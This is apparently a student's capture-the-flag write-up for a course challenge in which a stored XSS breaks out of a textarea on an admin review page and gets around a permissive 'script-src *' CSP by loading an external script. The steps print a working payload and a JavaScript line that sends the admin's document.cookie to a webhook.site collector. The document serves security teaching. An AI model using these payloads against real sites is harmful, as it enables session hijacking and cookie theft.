# Challenge `Read my lips: No more scripts!` writeup

## Vulnerability
- The website is vulnerable to **Stored Cross-Site Scripting** (Stored XSS), beacuse the malicious payload is stored in the database through the blog post creation form and is later executed when the `admin` opens the submitted feature request.
- Even though the developers attempted to escape user input properly, they failed to consider how the blog post content is rendered inside the HTML structure during the admin review phase.
- When the admin reviews a post, the blog post content is embedded inside a `<textarea>` tag, wich allows an attacker to prematurely break out of the `<textarea>` and inject arbitrary HTML/JavaScript.
- While the content inside a `<textarea>` tag is treated as plain text and not interpreted as HTML, the escaping seems safe; however, closing the tag (`</textarea>` ) itself is not escaped, making possible to exit the tag and inject executable JavaScript on the page that the admin loads in its browser.
- The introduction of a `Content Security Policy (CSP)` intended to block inline JavaScript. However, the CSP contains a dangerously permissive directive `script-src *` that disables inline scripts but allows loading external JavaScript files from any origin, including attacker‑controlled domains. Therefore, instead of injecting inline code, the attacker can load a remote malicious script.

## Where
- The vulnerability occurs in the `blog post creation` form, more specifically in the post content field that is rendered with a `<textarea>` tag.

## Impact
- This vulnerability allows an attacker to execute arbitrary JavaScript code in the admin's browser as soon as the admin reviews the submitted blog post.
- By injecting a crafted payload into the blog's crafting form, the attacker can execute malicious scripts in the victim's browser, extract sensitive cookies belonging to the `admin`, as well as exfiltrate these cookies to a controlled server by the attacker for later retrieval and exploitation.
- The attack succeeds without relying on inline scripts, bypassing the `CSP` by loading malicious JavaScript from an external source.

## NOTE
- Given a permissive `CSP` configuration, the attacker needs only a one‑line payload to load external code, demonstrating that an attacker does not need to embed the entire malicious code in the payload, the malicious script can be hosted elsewhere and simply referenced. So, preventing inline scripts alone does not eliminate XSS risks.
- A `CSP` that allows external scripts from any origin (`*`) does not guarantee protection at all.
- We can observe an error in the browser console when using the same payload in the blog post content as in the challenge [(Go on and censor my posts)](go_on_and_censor_my_posts.md) indicating that the `CSP` blocks inline scripts, as shown by the message:
```
Content-Security-Policy: The page’s settings blocked an inline script (script-src-elem) from being executed because it violates the following directive: “script-src *”
```
- The flag obtained during exploitation was:
```
SSof{Inline_Scripts_are_not_allowed_with_this_CSP}
```

## Steps to reproduce
1. Open a browser in private/incognito mode to ensure a clean session.

2. Navigate to the URL: `http://ssof2526.challenges.cwte.me:25254`

3. Create a temporary endpoint to collect incoming requests using `Webhook` site (`https://webhook.site`) and get the unique URL to a bin (`https://webhook.site/dfd68f8c-8f78-4bea-a4f8-26158c074ef4`) where the content of the requests performed can be observed.

4. Inspecting the HTML of the site using developer tools, we can observe that the blog post content appears inside a `<textarea>` tag, making it possible to inject HTML by closing the tag. 

5. Create a blog post with a random title to be unique (and to don't have colisions with other blogs already created) like `OwO`, and any placeholder text for the content, for example `test`. Then click in the `Create post` button.

6. Acess the `sigma` cluster through ssh:
```
ssh ist1112269@sigma.tecnico.ulisboa.pt
```

7. Create a file [(script.js)](scripts/script.js) with the content of the desired malicious payload that closes the `<textarea>` and executes JavaScript:
```js
location='https://webhook.site/dfd68f8c-8f78-4bea-a4f8-26158c074ef4/'+document.cookie;
```


8. Move the file into the `web` folder, in order to get accessible through the link: `https://web.tecnico.ulisboa.pt/ist1112269/script.js`, in order to host the JavaScript code in an external link.

9. Craft the malicious payload to be inserted in the content of the blog post, using that external link:
```html
</textarea><script src='https://web.tecnico.ulisboa.pt/ist1112269/script.js'></script>
```

10. Click in the button `Update post and send it for admin review`, in order to store the payload and trigger execution when the `admin` opens the review page.

11. The website will answer with:
```
Thanks, your post is now under review by our admins.
28ef3c76c9d38b82469d448b6fadb20e35e5964af4514770761ac718613ff917
Thanks for contributing!
```

12. Wait until the `admin` opens the feedback entry. Then, the stored XSS executes in its browser, sending their cookies to the controlled `Webhook` endpoint.

13. Now, we can inspect the captured request accessing the server's dashboard:
```
https://webhook.site/#!/view/dfd68f8c-8f78-4bea-a4f8-26158c074ef4/
```
 
14. By inspecting the corresponding `GET` request received on the `Webhook` endpoint, we can extract the admin’s `SECRET` cookie, which contains the flag as the value.
The contents are visible directly in the `GET`'s URL:
```
https://webhook.site/dfd68f8c-8f78-4bea-a4f8-26158c074ef4/SECRET=SSof%7BInline_Scripts_are_not_allowed_with_this_CSP%7D
```

15. After decode the `URL encoding` of the `GET`, we can see in plain the cookie `SECRET` and its value:
```
https://webhook.site/dfd68f8c-8f78-4bea-a4f8-26158c074ef4/SECRET=SSof{Inline_Scripts_are_not_allowed_with_this_CSP}
```
